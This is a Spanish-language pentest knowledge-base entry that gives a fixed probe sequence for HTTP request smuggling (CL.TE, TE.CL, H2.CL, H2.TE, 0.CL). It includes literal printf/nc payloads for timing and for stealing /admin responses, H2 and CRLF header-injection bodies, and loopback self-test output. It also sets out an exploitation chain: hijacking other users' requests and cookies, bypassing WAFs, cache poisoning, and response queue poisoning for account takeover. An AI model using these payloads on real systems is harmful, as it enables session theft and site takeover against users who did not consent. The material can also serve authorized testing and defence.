# KB-SMUGGLE-01 — Secuencia fija de detección y explotación de desync (CL.TE/TE.CL/H2.CL/H2.TE/0.CL)

Estado: ✅ P1+P2 certificadas con `smuggle_probe.py` (banco loopback, oráculo de contenido + control negativo R39) | P3–P7 (superficie H2) pendientes de campo | Origen: corpus 2026 (PortSwigger advanced smuggling + HTTP/1.1 Must Die + WAFFLED arXiv 2503.10846) | Fecha-prueba-positiva: 2026-12-24 (loopback); campo pendiente

> Nace de la brecha: `web-app.md` tenía un párrafo de smuggling y nada más. El corpus
> completo 2021-2026 (H2 downgrading, response queue poisoning, 0.CL con early-response
> gadget, tunnelling sin reuso de conexión, desync desde el navegador) merece secuencia
> fija con payloads literales — porque el desync se pierde o se falsifica según el orden
> de las sondas y el keep-alive.

## ¿Cuándo? (señal-disparo exacta una-línea)

Cuando hay front-end/proxy/CDN/LB delante del origen (`cf_clearance`, `X-Cache`, `BIGipServer`,
`X-Varnish`, `Server: cloudflare`…) Y cualquiera de: 403/404 que el origen no justifica,
respuestas que parecen de OTRA petición, efectos de caché que persisten entre clientes,
o `curl --http2` responde `2` (surface H2).

## Precondiciones verificables

- [ ] `curl` disponible (o `resources/scripts/http_workbench.py` como banco alternativo).
- [ ] Banco de certificación: `python -B resources/scripts/smuggle_probe.py --self-test` (loopback, certifica la mecánica P1/P2 antes de salir a campo).
- [ ] Se conoce el baseline: `curl -sI https://T/` pegado (headers de la capa + del origen).
- [ ] Conexión con keep-alive (HTTP/1.1 por defecto en curl; no usar `-H 'Connection: close'`).
- [ ] Para H2: `curl -s --http2 -o /dev/null -w '%{http_version}\n' https://T/` → `2` = hay surface; `1.1` = probar ALPN override / h2c (hidden HTTP/2 support).

## Ejecución exacta (orden fijo — cada sonda con su lectura)

```bash
T=host.del.target
# ── P1 · CL.TE por timing (el origen espera cuerpo que no llega) ─────────────
# CL cubre exactamente "0\r\n\r\n" (5) + una petición POST smuggled SIN cuerpo
# completo: el origen (TE) corta el body en el terminator y luego espera 10 bytes
# de body del POST smugglado que nunca llega → timeout.
printf 'POST / HTTP/1.1\r\nHost: %s\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: %d\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nPOST / HTTP/1.1\r\nHost: %s\r\nContent-Length: 10\r\n\r\n' "$T" "$((5+63))" "$T" \
  | timeout 12 nc "$T" 80 -q - | head -1
# respuesta ~12s (timeout) = CL.TE por timing. Respuesta inmediata = probar P2/P3.

# ── P2 · Response stealing (oráculo de contenido, el definitivo) ─────────────
# Smuggle GET /admin: si la SIGUIENTE petición (la tuya, limpia) recibe la página
# de /admin antes que la suya → desync confirmado por contenido.
printf 'POST / HTTP/1.1\r\nHost: %s\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: %d\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nGET /admin HTTP/1.1\r\nHost: %s\r\n\r\nGET / HTTP/1.1\r\nHost: %s\r\n\r\n' "$T" "$((5+34))" "$T" "$T" | head -40
# Buscar en la salida: DOS respuestas — la de /admin (robada) y la de /.

# ── P3 · H2.CL (content-length inyectado en petición H2) ────────────────────
# El front H2 usa la longitud IMPLÍCITA H2; el origen H1 usa TU header CL → desync.
curl -s --http2 "$T/" -o /dev/null -w 'h2:%{http_version}\n'   # surface check
# Payload (Repeater/curl): petición H2 con header content-length: 0 inyectado y
# cuerpo = "GET /admin HTTP/1.1\r\nHost: T\r\nContent-Length: 10\r\n\r\nx=1".

# ── P4 · H2.TE (transfer-encoding: chunked que el front SHOULD-strip y no lo hace) ──
# Cuerpo = "0\r\n\r\nGET /admin HTTP/1.1\r\nHost: T\r\nFoo: bar".

# ── P5 · CRLF dentro de value H2 (cabecera smuggled por offsets binarios) ────
# Header H2 con value "bar\r\nTransfer-Encoding: chunked": al degradar a H1 el
# \r\n vuelve a ser delimitador → el origen ve DOS headers.

# ── P6 · 0.CL (el front ignora un CL que el origen honra) ───────────────────
# Requiere gadget de early-response en el origen (responde antes del body
# completo: HEAD, OPTIONS, errores 4xx tempranos) + doble desync. Sonda:
# OPTIONS/HEAD sobre la ruta y medir si algo responde antes del body.

# ── P7 · Tunnelling (funciona SIN reuso de conexión) ────────────────────────
# Petición completa dentro de otra vía H2: filtrar headers internos del front
# (X-Internal-*, X-Forwarded-For del LB) inyectando el nombre como header H2.
```

Secuencia de explotación tras confirmar: secuestrar peticiones ajenas (cookies
incluidas) → bypass del control frontal (el WAF nunca ve lo secuestrado) → veneno de
caché persistente → **response queue poisoning** (robar respuestas una a una = takeover
de cuenta/sitio) → tunnelling para leak de headers internos.

## Parser/salida esperada (formato + ejemplo REAL pegado de logs)

Salida = tabla `sonda | señal observada | veredicto`. Ejemplos REALES de
`python -B resources/scripts/smuggle_probe.py`:

```text
$ python -B resources/scripts/smuggle_probe.py --self-test
  [ok] P2/te: 3 respuestas
  [ok] P2/te: /admin robada antes de la propia
  [ok] P2/te: el origen vio 3 peticiones (POST + smuggled + propia)
  [ok] P2/cl: 2 respuestas (el CL se come el smuggled)
  [ok] P2/cl: sin /admin en ninguna respuesta
  [ok] P1/te: una respuesta (la del POST) y luego silencio
  [ok] P1/te: deadline alcanzado (muda ≥ 1.4s)
  [ok] P1/te: el origen procesó la 1ª petición y nada más
  [ok] fail-closed: puerto muerto → rc=2
SELF-TEST PASS: P2 robo confirmado por contenido (3 respuestas, /admin robada) + control negativo CL limpio (2 respuestas) + P1 timing mudo ≥deadline + fail-closed rc=2
```

```text
$ python -B resources/scripts/smuggle_probe.py --probe 127.0.0.1:18082 --deadline 2.0
PROBE 127.0.0.1:18082 — smuggle-probe/1.0 (trazer portable)
sonda        | señal                                                | veredicto
baseline     | GET / limpio → 6 bytes | referencia del oráculo
P1 timing    | 1 respuesta y luego silencio hasta el deadline       | timing: el origen se quedó esperando body (abre la puerta, no juzga)
P2 stealing  | 3 respuestas; la 2ª no coincide con el baseline      | CL.TE CONFIRMADO por contenido (robo de respuesta)
```

## Prueba positiva (¿cómo sabrás que funcionó ESTA vez?) → oráculo R39 fila correspondiente

El desync se confirma SOLO por contenido: la petición limpia siguiente recibe una
respuesta que NO es la suya (página de /admin, header inyectado, cookie ajena) — fila
`[B] ligadura` cuando el contenido robado lleva tu marca, y `[C] control negativo`:
la misma petición SIN el prefijo smugglado produce la respuesta correcta. Timing solo
abre la puerta (P1); el veredicto lo da P2. Sin contenido robado → negative finding.

Banco de certificación loopback (`resources/scripts/smuggle_probe.py --self-test`,
9 aserciones): P2/te → 3 respuestas con `/admin` robada en la posición 2 (antes de la
propia) y el origen viendo 3 peticiones; P2/cl → control negativo R39 limpio (2
respuestas, cero `/admin`); P1/te → 1 respuesta y muda ≥ deadline; fail-closed rc=2.
El oráculo está certificado: si el modo `te` diera 2 respuestas, el banco fallaría.

## Gotchas/confusiones (CONFUSIONES minadas)

- ⚠️ El timing (P1) da falsos positivos con backends lentos: siempre confirmar con P2 antes de reportar.
- ⚠️ El keep-alive muere solo: si el desync «aparece y desaparece», mide el timeout de la conexión (a veces el desync vive solo dentro de una ventana de reuso).
- ⚠️ `curl` normaliza `Transfer-Encoding` y colapsa dobles headers: para P3-P7 usar Burp Repeater (Inspector H2) o sockets crudos; curl solo para el surface check.
- ❌ No confundir H2.CL con «el server anuncia h2»: el hidden HTTP/2 support (H2 sin ALPN) es surface válida aunque `curl` negocie 1.1 — forzar con `--http2`.
- ⚠️ TE.TE (obfuscation §B1-F7 del dosier) produce errores RAROS pero reales: si CL.TE/TE.CL/H2 dan negativo, probar las 8 variantes de TE antes de cerrar.
- ⚠️ Response queue poisoning persiste hasta que la conexión se recycle: documentar la ventana exacta (cuántas peticiones afectados) o el reporte miente.

## Historial versión (v1fecha qué-cambió-porqué)

- v1 (2026-12-24): creación. Cosecha del corpus avanzado (PortSwigger advanced smuggling 2021-2026, HTTP/1.1 Must Die, WAFFLED) + expansión del párrafo único que había en `web-app.md`. Estado UNVERIFIED hasta primer engagement real que lo dispare (R32).
- v2 (2026-12-24): certificación P1+P2 con `resources/scripts/smuggle_probe.py` (banco loopback: origen TE vs origen CL, oráculo de contenido + control negativo R39 + timing mudo; 9/9 aserciones; modo campo `--probe` con tabla sonda|señal|veredicto). Estado ⚠️→✅ para P1/P2; P3–P7 (superficie H2) siguen de campo. Entrada en `bootstrap_portable.py` y puntero en `modules/bypass-matrix.md`.
